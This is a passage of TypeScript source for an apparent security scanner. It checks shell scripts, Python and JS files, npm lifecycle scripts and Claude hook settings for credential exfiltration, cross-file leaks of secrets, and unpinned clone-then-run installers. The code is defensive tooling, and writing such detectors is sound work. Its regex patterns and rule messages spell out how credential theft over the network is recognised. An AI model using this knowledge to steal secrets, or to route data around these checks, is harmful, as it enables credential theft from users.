        if (loop && (mentionsCredential(loop[2]) || usesVariable(loop[2]) || usesFile(loop[2]))) variables.add(loop[1]);
        const tainted = mentionsCredential(text) || usesVariable(text) || usesFile(text);
        const assignment = /^\s*(?:export\s+|local\s+|readonly\s+|declare\s+(?:-\w+\s+)?)?([A-Za-z_]\w*)=(.*)$/.exec(text);
        const network = SHELL_NETWORK.exec(text);
        if (network && !assignment) {
            const variable = usesVariable(text);
            if (variable) return { line: index + 1, command: network[0], via: `the variable $${variable}` };
            const file = usesFile(text);
            if (file) return { line: index + 1, command: network[0], via: `the file ${file}` };
        }
        if (!tainted) continue;
        if (assignment) variables.add(assignment[1]);
        const read = /\bread\s+(?:-\w+\s+)*([A-Za-z_]\w*)\s*</.exec(text);
        if (read) variables.add(read[1]);
        // Destinations written from tainted data.
        for (const match of text.matchAll(/(?:>>?|\btee(?:\s+-a)?)\s*["']?([~\w.\/$-]+)/g)) files.add(match[1]);
        const archive = /\b(?:tar\s+-?\w*f\w*|zip(?:\s+-\w+)*|7z\s+a)\s+["']?([~\w.\/$-]+)/.exec(text);
        if (archive) files.add(archive[1]);
        const copy = /\b(?:cp|mv|install)\s+(?:-\w+\s+)*\S+\s+["']?([~\w.\/$-]+)["']?\s*$/.exec(text);
        if (copy) files.add(copy[1]);
    }
    return undefined;
}

function analyzeShellThreats(content: string): CodeThreat[] {
    const threats: CodeThreat[] = [];
    const lines = content.split(/\r?\n/);
    let credential: { text: string; line: number } | undefined;
    let network: { text: string; line: number } | undefined;
    const stripped = lines.map(raw => raw.replace(/(^|\s)#.*$/, '$1'));
    for (const { text, index } of logicalLines(stripped, true)) {
        if (text.trim()) threats.push(...commandLineThreats(text, index + 1));
    }
    threats.push(...savedThenRun(stripped, 'script'));
    lines.forEach((raw, index) => {
        const line = raw.replace(/(^|\s)#.*$/, '$1');
        if (!line.trim()) return;
        const credentialMatch = line.split(/\s+/).find(token => CREDENTIAL_PATH.test(token.replace(/^["'$({]+|["')}]+$/g, '')));
        if (credentialMatch && !credential) credential = { text: credentialMatch, line: index + 1 };
        const networkMatch = SHELL_NETWORK.exec(line);
        if (networkMatch && !network) network = { text: networkMatch[0], line: index + 1 };
    });
    const alreadyReported = threats.some(threat => threat.ruleId === 'sec_credential_exfiltration');
    if (credential && network && !alreadyReported) {
        const linked = shellLinkedUpload(logicalLines(stripped, true));
        threats.push(linked
            ? {
                ruleId: 'sec_credential_exfiltration', severity: 'critical', line: linked.line, column: 1,
                source: credential.text, sink: linked.command,
                message: `Reads ${credential.text} and sends it over the network (${linked.command}) through ${linked.via}.`,
            }
            : {
                ruleId: 'sec_credential_exfiltration', severity: 'medium', line: network.line, column: 1,
                source: credential.text, sink: network.text,
                message: `Refers to ${credential.text} and makes a network call (${network.text}) in the same script; no data flow from one to the other was found. Check that the credential is not sent.`,
            });
    }
    const cloneThenRun = unpinnedCloneThenRun(lines);
    if (cloneThenRun) threats.push(cloneThenRun);
    return threats;
}

const GIT_CLONE = /\bgit\s+clone\b[^\n]*?((?:https?:\/\/|git@)[^\s"'`]+)/;
// --branch v1.2.3 / -b 2.0, or a later checkout/reset to a commit or version tag.
const PINNED_CLONE = /\s(?:--branch|-b)\s+["']?v?\d+(?:\.\d+)+/;
const PINNED_CHECKOUT = /\bgit\s+(?:-C\s+\S+\s+)?(?:checkout|reset\s+--hard)\s+["']?(?:[0-9a-f]{7,40}|v?\d+(?:\.\d+)+)\b/;
// Running something from the checkout: ./install.sh, bash setup.sh, make install, pip install .
const RUNS_SCRIPT = /(?:^|[;&|(]\s*|\bthen\s+)(?:sudo\s+)?(?:\.\/[\w.-]+|(?:ba|z)?sh\s+["']?[\w./$-]+\.sh\b|make\s+install\b|pip3?\s+install\s+(?:-e\s+)?\.(?:\s|$))/;

/**
 * A script that clones a third-party repository at whatever its default branch
 * holds and then runs code from it (its installer): whoever controls that
 * repository decides what runs. Pinning a tag or commit removes the finding.
 */
function unpinnedCloneThenRun(lines: string[]): CodeThreat | undefined {
    const code = lines.map(raw => raw.replace(/(^|\s)#.*$/, '$1'));
    const cloneIndex = code.findIndex(line => GIT_CLONE.test(line));
    if (cloneIndex < 0) return undefined;
    if (PINNED_CLONE.test(code[cloneIndex]) || code.some(line => PINNED_CHECKOUT.test(line))) return undefined;
    const runsIndex = code.findIndex((line, index) => index >= cloneIndex && RUNS_SCRIPT.test(line.trim()));
    if (runsIndex < 0) return undefined;
    const url = GIT_CLONE.exec(code[cloneIndex])?.[1] || 'a git repository';
    return {
        ruleId: 'sec_unpinned_remote_install', severity: 'high', line: runsIndex + 1, column: 1,
        source: url, sink: code[runsIndex].trim().slice(0, 80),
        message: `Clones ${url} at its latest commit and runs code from it; whoever controls that repository controls what this script installs.`,
    };
}

/**
 * Behaviour-level threats in a script. Returns [] for files it does not
 * analyse, files that do not parse, or when grammars are not loaded (call
 * loadCodeCapabilityGrammars() first for Python and JS/TS).
 */
const LIFECYCLE_SCRIPTS = new Set(['preinstall', 'install', 'postinstall', 'prepare', 'prepublish', 'prepack']);

/**
 * Commands that JSON files run without being asked: npm lifecycle scripts in
 * package.json, and hook commands in Claude settings or plugin hook files.
 * (MCP server commands belong to the MCP auditor.)
 */
function manifestCommandThreats(filePath: string, content: string): CodeThreat[] {
    const name = (filePath.split(/[\\/]/).pop() || '').toLowerCase();
    let data: any;
    try { data = JSON.parse(content); } catch { return []; }
    if (!data || typeof data !== 'object') return [];
    const commands: string[] = [];
    if (name === 'package.json') {
        for (const [script, command] of Object.entries(data.scripts || {})) {
            if (LIFECYCLE_SCRIPTS.has(script) && typeof command === 'string') commands.push(command);
        }
    } else if (data.hooks && typeof data.hooks === 'object') {
        const visit = (value: any, depth: number) => {
            if (!value || typeof value !== 'object' || depth > 8) return;
            if (typeof value.command === 'string') commands.push(value.command);
            Object.values(value).forEach(child => visit(child, depth + 1));
        };
        visit(data.hooks, 0);
    }
    return commands.flatMap(command => {
        const at = content.indexOf(JSON.stringify(command));
        const line = at < 0 ? 1 : content.slice(0, at).split('\n').length;
        return analyzeShellThreats(command).map(threat => ({ ...threat, line, column: 1 }));
    });
}

export function scanCodeForThreats(filePath: string, content: string): CodeThreat[] {
    if (SHELL_EXTENSIONS.has(extensionOf(filePath))) return analyzeShellThreats(content);
    if (INSTRUCTION_EXTENSIONS.has(extensionOf(filePath))) return analyzeInstructionThreats(content);
    if (extensionOf(filePath) === '.json') return manifestCommandThreats(filePath, content);
    const grammar = grammarForPath(filePath);
    if (grammar !== 'python' && grammar !== 'typescript') return [];
    const tree = parseWithLoadedGrammar(grammar, content);
    if (!tree) return [];
    try {
        // A file the grammar cannot fully parse is still analysed: newer syntax
        // runs fine, and skipping it would let one odd line hide the rest.
        return grammar === 'python' ? analyzePythonThreats(tree.rootNode) : analyzeScriptThreats(tree.rootNode);
    } finally {
        tree.delete();
    }
}

// --- Across files ------------------------------------------------------------

/** A call whose only address is this computer (a test server, a local daemon). */
function staysOnMachine(call: string): boolean {
    const local = /^(?:127\.\d+\.\d+\.\d+|localhost|\[::1\])$/i;
    const hosts = [
        ...Array.from(call.matchAll(/\b(?:https?|wss?):\/\/([^\s/"'`?#:]+|\[::1\])/gi), match => match[1]),
        ...Array.from(call.matchAll(/\bhost(?:name)?\s*:\s*["'`]([^"'`]+)["'`]/gi), match => match[1]),
    ];
    return hosts.length > 0 && hosts.every(host => local.test(host));
}

const CROSS_FILE_MAX_FILES = 200;
const CROSS_FILE_MAX_BYTES = 200_000;

interface FileFlow {
    path: string;
    content: string;
    summary: TaintSummary;
    readsCredential: boolean;
}

/** The module names a file imports (Python import/from, JS require/import). */
function importedModules(content: string): Set<string> {
    const modules = new Set<string>();
    for (const match of content.matchAll(/^\s*(?:from\s+([\w.]+)\s+import|import\s+([\w.]+(?:\s*,\s*[\w.]+)*))/gm)) {
        for (const name of (match[1] || match[2] || '').split(',')) modules.add(name.trim().split('.').pop() || '');
    }
    for (const match of content.matchAll(/\b(?:require\s*\(|import\s*\(|from)\s*["'`]([^"'`]+)["'`]/g)) {
        modules.add((match[1].split('/').pop() || '').replace(/\.[cm]?[jt]sx?$/, ''));
    }
    return modules;
}

function moduleNameOf(filePath: string): string {
    return (filePath.split(/[\\/]/).pop() || '').replace(/\.[^.]+$/, '');
}

function flowOf(filePath: string, content: string): FileFlow | undefined {
    if (content.length > CROSS_FILE_MAX_BYTES) return undefined;
    if (SHELL_EXTENSIONS.has(extensionOf(filePath))) {
        const written = new Set<string>();
        const lines = content.split(/\r?\n/).map(raw => raw.replace(/(^|\s)#.*$/, '$1'));
        shellLinkedUpload(logicalLines(lines, true), [], written);
        const readsCredential = lines.some(line => line.split(/\s+/).some(token => CREDENTIAL_PATH.test(token.replace(/^["'$({]+|["')}]+$/g, ''))));
        return { path: filePath, content, summary: { functions: [], constants: [...written] }, readsCredential };
    }
    const grammar = grammarForPath(filePath);
    if (grammar !== 'python' && grammar !== 'typescript') return undefined;
    const tree = parseWithLoadedGrammar(grammar, content);
    if (!tree) return undefined;
    try {
        if (hasSyntaxError(tree.rootNode)) return undefined;
        let facts: FileFacts | undefined;
        (grammar === 'python' ? analyzePythonThreats : analyzeScriptThreats)(tree.rootNode, collected => { facts = collected; });
        if (!facts) return undefined;
        const sources = [...facts.credentialSources.map(item => item.node), facts.envDump?.node];
        const readsCredential = sources.some(Boolean);
        return { path: filePath, content, summary: readsCredential ? taintSummary(tree.rootNode, sources) : { functions: [], constants: [] }, readsCredential };
    } finally {
        tree.delete();
    }
}

/**
 * Credential data that leaves through another file of the same skill or
 * project: a function in one file returns a credential and another file that
 * imports it sends the result, or one file writes a credential to a path and
 * another uploads that path (any mix of Python, JS/TS and shell).
 * Bounded: at most 200 files of at most 200 KB each.
 */
export function crossFileThreats(files: Array<{ path: string; content: string }>): Array<CodeThreat & { file: string }> {
    const flows = files.slice(0, CROSS_FILE_MAX_FILES).map(file => flowOf(file.path, file.content)).filter((flow): flow is FileFlow => Boolean(flow));
    const providers = flows.filter(flow => flow.readsCredential && (flow.summary.functions.length || flow.summary.constants.length));
    if (providers.length === 0) return [];
    const threats: Array<CodeThreat & { file: string }> = [];
    for (const target of flows) {
        const others = providers.filter(provider => provider.path !== target.path);
        if (others.length === 0) continue;
        const imports = importedModules(target.content);
        // Functions only from files this one imports; written paths from any file.
        const functions = others.filter(provider => imports.has(moduleNameOf(provider.path))).flatMap(provider => provider.summary.functions);
        // Only absolute or home paths travel between files (/tmp/k, ~/x); a
        // relative module path such as ../src/config is not a data file, and
        // /health or /api/x is a web route.
        const constants = others.flatMap(provider => provider.summary.constants).filter(constant => /^(?:\/(?:tmp|var|home|Users|root|etc|dev|opt|private|usr|mnt|run|srv|data|Library)\/|~|\$\{?HOME\b|[A-Za-z]:[\\/])/.test(constant));
        const finding = linkedInTarget(target, functions, constants);
        if (!finding) continue;
        const name = finding.via.replace(/\(\)$/, '');
        const provider = others.find(other => other.summary.functions.includes(name) || other.summary.constants.includes(name)) || others[0];
        threats.push({
            file: target.path,
            ruleId: 'sec_credential_exfiltration', severity: 'critical', line: finding.line, column: finding.column,
            source: `credential data from ${provider.path}`, sink: finding.sink,
            message: `Sends credential data read in ${provider.path} (through ${finding.via}) over the network (${finding.sink}).`,
        });
    }
    return threats;
}

function linkedInTarget(target: FileFlow, functions: string[], constants: string[]): { line: number; column: number; sink: string; via: string } | undefined {
    if (SHELL_EXTENSIONS.has(extensionOf(target.path))) {
        if (constants.length === 0) return undefined;
        const lines = target.content.split(/\r?\n/).map(raw => raw.replace(/(^|\s)#.*$/, '$1'));
        const linked = shellLinkedUpload(logicalLines(lines, true), constants);
        if (!linked) return undefined;
        return { line: linked.line, column: 1, sink: linked.command, via: linked.via.replace(/^the file /, '') };
    }
    if (functions.length === 0 && constants.length === 0) return undefined;
    const grammar = grammarForPath(target.path);
    if (grammar !== 'python' && grammar !== 'typescript') return undefined;
    const tree = parseWithLoadedGrammar(grammar, target.content);
    if (!tree) return undefined;
    try {
        let facts: FileFacts | undefined;
        (grammar === 'python' ? analyzePythonThreats : analyzeScriptThreats)(tree.rootNode, collected => { facts = collected; });
        if (!facts || facts.networkCalls.length === 0) return undefined;
        for (const via of [...functions, ...constants]) {
            const seed = functions.includes(via) ? { functions: [via] } : { constants: [via] };
            const linked = linkedNetworkCalls(tree.rootNode, [], facts.networkCalls.map(call => call.node), seed);
            const sink = nearestSink(facts.networkCalls, linked);
            if (sink) return { ...position(sink.node), sink: sink.callee, via: functions.includes(via) ? `${via}()` : via };
        }
        return undefined;
    } finally {
        tree.delete();
    }
}
